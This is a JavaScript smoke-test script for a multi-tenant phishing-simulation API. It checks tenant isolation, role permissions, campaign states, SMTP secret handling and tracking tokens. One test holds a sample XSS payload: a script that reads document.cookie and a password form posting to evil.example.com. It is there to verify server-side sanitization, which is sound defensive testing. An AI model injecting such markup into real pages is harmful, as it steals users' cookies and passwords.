#!/usr/bin/env node
// HTTP-level smoke tests run against a live instance of the API.
//
// Why this exists instead of Jest specs: the installed @nestjs/* packages ship as
// pure ESM, which Jest's CommonJS runner cannot `require()` (see README "Known
// limitations"). Any spec that imports a real Nest-decorated class crashes the whole
// suite. Rather than mock around that indefinitely, this script exercises the rules
// that actually matter for a multi-tenant security product — tenant isolation, RBAC,
// campaign state transitions, tracking token validity — over real HTTP against a
// running server. Start the API (`npm run start:dev`) before running this.
//
// Usage: node test/smoke.mjs [API_URL] [PUBLIC_URL]

const API_URL = process.argv[2] ?? process.env.API_URL ?? 'http://localhost:3001/api/v1';
const PUBLIC_URL = process.argv[3] ?? process.env.PUBLIC_BASE_URL ?? 'http://localhost:3001';

let passed = 0;
let failed = 0;

function assert(condition, message) {
  if (condition) {
    passed += 1;
    console.log(`  ✓ ${message}`);
  } else {
    failed += 1;
    console.error(`  ✗ ${message}`);
  }
}

async function api(path, options = {}, token) {
  const response = await fetch(`${API_URL}${path}`, {
    ...options,
    headers: {
      'Content-Type': 'application/json',
      ...(token ? { Authorization: `Bearer ${token}` } : {}),
      ...options.headers,
    },
  });
  const body = await response.json().catch(() => null);
  return { status: response.status, body };
}

async function signup(name, organizationName, email) {
  const { status, body } = await api('/auth/signup', {
    method: 'POST',
    body: JSON.stringify({ name, organizationName, email, password: 'password123' }),
  });
  if (status !== 201 && status !== 200) {
    throw new Error(`signup failed for ${email}: ${status} ${JSON.stringify(body)}`);
  }
  return body;
}

async function login(email, password) {
  const { status, body } = await api('/auth/login', { method: 'POST', body: JSON.stringify({ email, password }) });
  if (status !== 201 && status !== 200) {
    throw new Error(`login failed for ${email}: ${status} ${JSON.stringify(body)}`);
  }
  return body;
}

async function testTenantIsolation(orgA, orgB) {
  console.log('\nTenant isolation');
  const stamp = Date.now();

  const { status: createStatus, body: employee } = await api(
    '/employees',
    { method: 'POST', body: JSON.stringify({ email: `alice-${stamp}@example.com`, firstName: 'Alice', lastName: 'Martin' }) },
    orgA.accessToken,
  );
  assert(createStatus === 201 || createStatus === 200, 'org A can create its own employee');

  const { status: crossReadStatus } = await api(`/employees/${employee.id}`, {}, orgB.accessToken);
  assert(crossReadStatus === 404, "org B cannot read org A's employee by ID (got 404, not the record)");

  const { status: crossDeleteStatus } = await api(`/employees/${employee.id}`, { method: 'DELETE' }, orgB.accessToken);
  assert(crossDeleteStatus === 404, "org B cannot delete org A's employee");

  const { status: ownReadStatus } = await api(`/employees/${employee.id}`, {}, orgA.accessToken);
  assert(ownReadStatus === 200, 'org A can still read its own employee after the cross-tenant attempts');
}

async function testRbac() {
  console.log('\nRBAC (ANALYST vs ADMIN/OWNER)');
  const analyst = await login('analyst@humely.io', 'password');
  assert(analyst.user.role === 'ANALYST', 'seeded analyst account has ANALYST role');

  const { status: readStatus } = await api('/campaigns', {}, analyst.accessToken);
  assert(readStatus === 200, 'ANALYST can read campaigns');

  const { status: createStatus, body: createBody } = await api(
    '/campaigns',
    { method: 'POST', body: JSON.stringify({ name: 'Should be rejected', objective: 'REDUCE_CLICKS', scenarioId: '00000000-0000-0000-0000-000000000000' }) },
    analyst.accessToken,
  );
  assert(createStatus === 403, `ANALYST cannot create a campaign (got ${createStatus}: ${JSON.stringify(createBody)})`);

  const { status: employeeWriteStatus } = await api(
    '/employees',
    { method: 'POST', body: JSON.stringify({ email: 'blocked@example.com', firstName: 'X', lastName: 'Y' }) },
    analyst.accessToken,
  );
  assert(employeeWriteStatus === 403, 'ANALYST cannot create an employee');
}

async function testCampaignStateMachine(owner) {
  console.log('\nCampaign state machine');
  const stamp = Date.now();

  const { body: employee } = await api(
    '/employees',
    { method: 'POST', body: JSON.stringify({ email: `bob-${stamp}@example.com`, firstName: 'Bob', lastName: 'Durand' }) },
    owner.accessToken,
  );
  const { body: scenarios } = await api('/scenarios', {}, owner.accessToken);
  const scenarioId = scenarios[0]?.id;
  assert(Boolean(scenarioId), 'system scenario library is seeded and reachable');

  const { status: createStatus, body: campaign } = await api(
    '/campaigns',
    { method: 'POST', body: JSON.stringify({ name: `Smoke test ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId, employeeIds: [employee.id] }) },
    owner.accessToken,
  );
  assert(createStatus === 201 || createStatus === 200, 'campaign created in DRAFT with one recipient');
  assert(campaign.status === 'DRAFT', 'new campaign starts in DRAFT');

  const { status: cancelBeforeLaunch } = await api(`/campaigns/${campaign.id}/pause`, { method: 'POST' }, owner.accessToken);
  assert(cancelBeforeLaunch === 409, 'pausing a DRAFT campaign is rejected (only RUNNING can be paused)');

  const { status: launchStatus, body: launchBody } = await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, owner.accessToken);
  assert(launchStatus === 201 || launchStatus === 200, `campaign launches successfully (${JSON.stringify(launchBody)})`);

  // Delivery may run through the BullMQ worker asynchronously; poll briefly for completion.
  let finalStatus = null;
  for (let attempt = 0; attempt < 10; attempt += 1) {
    const { body } = await api(`/campaigns/${campaign.id}`, {}, owner.accessToken);
    finalStatus = body.status;
    if (finalStatus === 'COMPLETED') break;
    await new Promise((resolve) => setTimeout(resolve, 500));
  }
  assert(finalStatus === 'COMPLETED', `campaign reaches COMPLETED after launch (last seen: ${finalStatus})`);

  const { status: relaunchStatus } = await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, owner.accessToken);
  assert(relaunchStatus === 409, 'a COMPLETED campaign cannot be launched again');

  const { status: cancelCompletedStatus } = await api(`/campaigns/${campaign.id}/cancel`, { method: 'POST' }, owner.accessToken);
  assert(cancelCompletedStatus === 409, 'a COMPLETED campaign cannot be cancelled');
}

async function testTemplateIsolationAndRbac(orgA, orgB) {
  console.log('\nPage/email template isolation, RBAC and sanitization');
  const stamp = Date.now();

  const maliciousBody = '<div onclick="alert(1)">Hello</div><script>alert(document.cookie)</script><form action="https://evil.example.com/collect" method="post"><input name="password" type="password" /></form>';

  const { status: createStatus, body: template } = await api(
    '/page-templates',
    { method: 'POST', body: JSON.stringify({ name: `Template ${stamp}`, category: 'Général', contentType: 'HTML', body: maliciousBody }) },
    orgA.accessToken,
  );
  assert(createStatus === 201 || createStatus === 200, 'org A can create a custom page template');
  assert(!template.body.includes('<script'), 'stored template body has <script> stripped by server-side sanitization');
  assert(!template.body.includes('onclick'), 'stored template body has inline event handler attributes stripped');

  const { status: crossReadStatus } = await api(`/page-templates/${template.id}`, {}, orgB.accessToken);
  assert(crossReadStatus === 404, "org B cannot read org A's private page template");

  const { status: crossUpdateStatus } = await api(
    `/page-templates/${template.id}`,
    { method: 'PATCH', body: JSON.stringify({ name: 'Hijacked', category: 'Général', contentType: 'HTML', body: '<p>hijacked</p>' }) },
    orgB.accessToken,
  );
  assert(crossUpdateStatus === 404, "org B cannot modify org A's private page template");

  const { body: orgBLibrary } = await api('/page-templates', {}, orgB.accessToken);
  assert(!orgBLibrary.some((t) => t.id === template.id), "org A's private template never appears in org B's library listing");

  const { body: emailTemplates } = await api('/email-templates', {}, orgA.accessToken);
  assert(emailTemplates.some((t) => t.organizationId === null), 'system email templates are visible to every organization');

  const analyst = await login('analyst@humely.io', 'password');
  const { status: analystCreateStatus } = await api(
    '/page-templates',
    { method: 'POST', body: JSON.stringify({ name: 'Blocked', category: 'Général', contentType: 'HTML', body: '<p>x</p>' }) },
    analyst.accessToken,
  );
  assert(analystCreateStatus === 403, 'ANALYST cannot create a page template');

  const { status: adminAsTenantStatus } = await api('/admin/page-templates', {}, orgA.accessToken);
  assert(adminAsTenantStatus === 403, 'a regular tenant OWNER cannot access the platform-admin template endpoints');
}

async function testSmtpConfigIsolation(orgA, orgB) {
  console.log('\nSMTP config isolation and secret handling');

  const { status: upsertStatus, body: config } = await api(
    '/settings/smtp',
    { method: 'PUT', body: JSON.stringify({ host: 'smtp.example.com', port: 587, encryption: 'STARTTLS', username: 'user', password: 'super-secret', fromEmail: 'send@example.com', fromName: 'Org A' }) },
    orgA.accessToken,
  );
  assert(upsertStatus === 200 || upsertStatus === 201, 'org A can configure its own SMTP settings');
  assert(!('password' in config) && !('passwordEncrypted' in config), 'the SMTP password is never returned by the API, not even encrypted');
  assert(config.hasPassword === true, 'the API exposes only a boolean flag for password presence');

  const { status: orgBReadStatus, body: orgBConfig } = await api('/settings/smtp', {}, orgB.accessToken);
  assert(orgBReadStatus === 200 && orgBConfig === null, "org B has no visibility into org A's SMTP configuration");

  const analyst = await login('analyst@humely.io', 'password');
  const { status: analystSmtpStatus } = await api('/settings/smtp', {}, analyst.accessToken);
  assert(analystSmtpStatus === 403, 'ANALYST cannot access SMTP settings at all');
}

async function testTrackingTokenValidity() {
  console.log('\nTracking token validity');

  const clickResponse = await fetch(`${PUBLIC_URL}/t/not-a-real-token`, { redirect: 'manual' });
  assert(clickResponse.status === 302, `an unknown tracking token still redirects gracefully (got ${clickResponse.status})`);
  const location = clickResponse.headers.get('location') ?? '';
  assert(location.includes('/s/invalid'), `invalid token redirects to the "invalid link" page (got ${location})`);

  const { status: simStatus } = await api('/public/simulation/not-a-real-token');
  assert(simStatus === 410, `the public simulation API rejects an unknown token with 410 Gone (got ${simStatus})`);
}

async function main() {
  console.log(`Running smoke tests against ${API_URL}`);
  try {
    // Only two signups for the whole suite (the auth signup route is rate-limited to 5/min) —
    // every test that needs two isolated tenants reuses these same two organizations.
    const stamp = Date.now();
    const orgA = await signup('Owner A', `Org A ${stamp}`, `owner-a-${stamp}@example.com`);
    const orgB = await signup('Owner B', `Org B ${stamp}`, `owner-b-${stamp}@example.com`);

    await testTenantIsolation(orgA, orgB);
    await testRbac();
    await testCampaignStateMachine(orgA);
    await testTemplateIsolationAndRbac(orgA, orgB);
    await testSmtpConfigIsolation(orgA, orgB);
    await testTrackingTokenValidity();
  } catch (error) {
    failed += 1;
    console.error('\nSmoke test crashed:', error);
  }

  console.log(`\n${passed} passed, ${failed} failed`);
  process.exit(failed > 0 ? 1 : 0);
}

main();
